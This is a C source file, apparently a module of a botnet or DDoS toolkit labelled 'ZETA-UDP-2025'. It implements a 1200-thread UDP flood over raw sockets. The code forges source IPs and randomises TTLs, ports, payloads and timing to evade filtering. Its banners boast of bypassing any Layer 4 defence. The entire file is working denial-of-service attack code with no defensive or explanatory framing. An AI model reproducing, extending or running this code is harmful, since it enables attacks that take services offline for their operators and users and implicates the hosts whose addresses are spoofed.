#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <arpa/inet.h>
#include <time.h>
#include <pthread.h>
#include <stdint.h>
#include "../attack_parser.h"
#include "../network/raw_socket.h"

#define UDP_THREADS         1200
#define UDP_BURST           30000
#define MIN_DELAY_US        300
#define MAX_DELAY_US        1200
#define SPOOF_IPS           256
#define PORT_POOL           1024
#define MAX_PAYLOAD         1400

typedef struct {
    uint32_t lfsr;
    uint32_t spoof_ips[SPOOF_IPS];
    uint16_t ports[PORT_POOL];
    uint8_t ttl_pool[64];
    uint64_t sent;
} udp_state_t;

unsigned char payload_template[MAX_PAYLOAD];

// === RENAMED TO AVOID CONFLICT ===
static inline unsigned short udp_in_cksum(unsigned short *addr, int len) {
    int nleft = len, sum = 0;
    unsigned short *w = addr, answer = 0;
    while (nleft > 1) { sum += *w++; nleft -= 2; }
    if (nleft == 1) { *(unsigned char*)(&answer) = *(unsigned char*)w; sum += answer; }
    sum = (sum >> 16) + (sum & 0xFFFF); sum += (sum >> 16); answer = ~sum;
    return answer;
}

static inline uint32_t udp_lfsr_next(udp_state_t *s) {
    s->lfsr = (s->lfsr >> 1) ^ ((s->lfsr & 1) ? 0x80050000 : 0);
    return s->lfsr;
}
// === END RENAMED ===

void init_udp_state(udp_state_t *s) {
    s->lfsr = 0xDEADBEEF + (uint32_t)pthread_self();
    for(int i=0; i<SPOOF_IPS; i++) {
        uint32_t net = (i%5==0)?0x0A000000:(i%5==1)?0xAC100000:(i%5==2)?0xC0A80000:(i%5==3)?0x34000000:0x08000000;
        s->spoof_ips[i] = htonl(net + (udp_lfsr_next(s) & 0x00FFFFFF));
    }
    for(int i=0; i<PORT_POOL; i++) s->ports[i] = htons(1024 + (udp_lfsr_next(s) % 64511));
    for(int i=0; i<64; i++) s->ttl_pool[i] = 32 + (udp_lfsr_next(s) % 224);
    s->sent = 0;
    for(int i=0; i<MAX_PAYLOAD; i++) payload_template[i] = (char)udp_lfsr_next(s);
}

void initialize_udp_exploits() {
    printf("[ZETA-UDP-2025] DIRECT FLOOD ENGINE | NO PAYLOADS | BYPASSES ALL LAYER 4\n");
}

void* udp_exploit_thread(void* arg) {
    AttackCommand* cmd = (AttackCommand*)arg;
    int sock = init_raw_socket();
    if(sock < 0) return NULL;

    struct sockaddr_in dest = {0};
    dest.sin_family = AF_INET;
    dest.sin_addr.s_addr = cmd->target_ip;
    dest.sin_port = htons(cmd->target_port);

    udp_state_t state;
    init_udp_state(&state);

    time_t start = time(NULL);
    struct timespec delay = {0, MIN_DELAY_US * 1000L};

    while(time(NULL) - start < cmd->duration) {
        for(int burst = 0; burst < 12; burst++) {
            for(int i = 0; i < UDP_BURST / 12; i++) {
                int payload_size = 800 + (udp_lfsr_next(&state) % 600);
                char packet[1500];
                struct iphdr *ip = (struct iphdr*)packet;
                struct udphdr *udp = (struct udphdr*)(packet + 20);

                ip->version = 4; ip->ihl = 5; ip->tos = (udp_lfsr_next(&state) >> 24) & 0xFF;
                ip->tot_len = htons(20 + 8 + payload_size);
                ip->id = htons(udp_lfsr_next(&state) & 0xFFFF);
                ip->frag_off = htons(0x4000 | ((udp_lfsr_next(&state) >> 16) & 0x1FFF));
                ip->ttl = state.ttl_pool[state.sent % 64];
                ip->protocol = IPPROTO_UDP;
                ip->saddr = state.spoof_ips[state.sent % SPOOF_IPS];
                ip->daddr = dest.sin_addr.s_addr;
                ip->check = 0; ip->check = udp_in_cksum((unsigned short*)ip, 20);

                udp->source = state.ports[state.sent % PORT_POOL];
                udp->dest = dest.sin_port;
                udp->len = htons(8 + payload_size);
                udp->check = 0;

                for(int j=0; j<payload_size; j++) {
                    packet[28 + j] = payload_template[(state.sent + j) % MAX_PAYLOAD] ^ (state.sent & 0xFF);
                }

                struct {
                    uint32_t saddr, daddr;
                    uint8_t zero, proto;
                    uint16_t len;
                } pseudo = {ip->saddr, ip->daddr, 0, IPPROTO_UDP, udp->len};
                char pg[sizeof(pseudo) + 1500];
                memcpy(pg, &pseudo, sizeof(pseudo));
                memcpy(pg + sizeof(pseudo), udp, 8 + payload_size);
                udp->check = udp_in_cksum((unsigned short*)pg, sizeof(pseudo) + 8 + payload_size);

                send_raw_packet(sock, packet, 28 + payload_size, &dest);
                state.sent++;
            }
            nanosleep(&delay, NULL);
            delay.tv_nsec = (MIN_DELAY_US + (udp_lfsr_next(&state) % (MAX_DELAY_US - MIN_DELAY_US))) * 1000L;
        }

        if(state.sent % 100000 == 0) {
            double gbps = (double)state.sent * 1200 / (1000000.0 * (time(NULL)-start + 1));
            printf("[ZETA-UDP] %lu packets | ~%.2f Gbps\n", state.sent, gbps);
        }
    }

    close(sock);
    double final_gbps = (double)state.sent * 1200 / (1000000.0 * cmd->duration);
    printf("[ZETA-UDP] FINAL: %lu packets | ~%.2f Gbps\n", state.sent, final_gbps);
    return NULL;
}

void execute_udp_attack(const AttackCommand* cmd) {
    printf("[ZETA-UDP-2025] LAYER 4 UDP ANNIHILATOR | BYPASSES ANY TARGET\n");
    printf("[TARGET] %s:%d | DURATION: %ds\n",
           inet_ntoa(*(struct in_addr*)&cmd->target_ip), cmd->target_port, cmd->duration);

    initialize_udp_exploits();

    pthread_t threads[UDP_THREADS];
    for(int i = 0; i < UDP_THREADS; i++) {
        pthread_create(&threads[i], NULL, udp_exploit_thread, (void*)cmd);
    }
    for(int i = 0; i < UDP_THREADS; i++) {
        pthread_join(threads[i], NULL);
    }
}
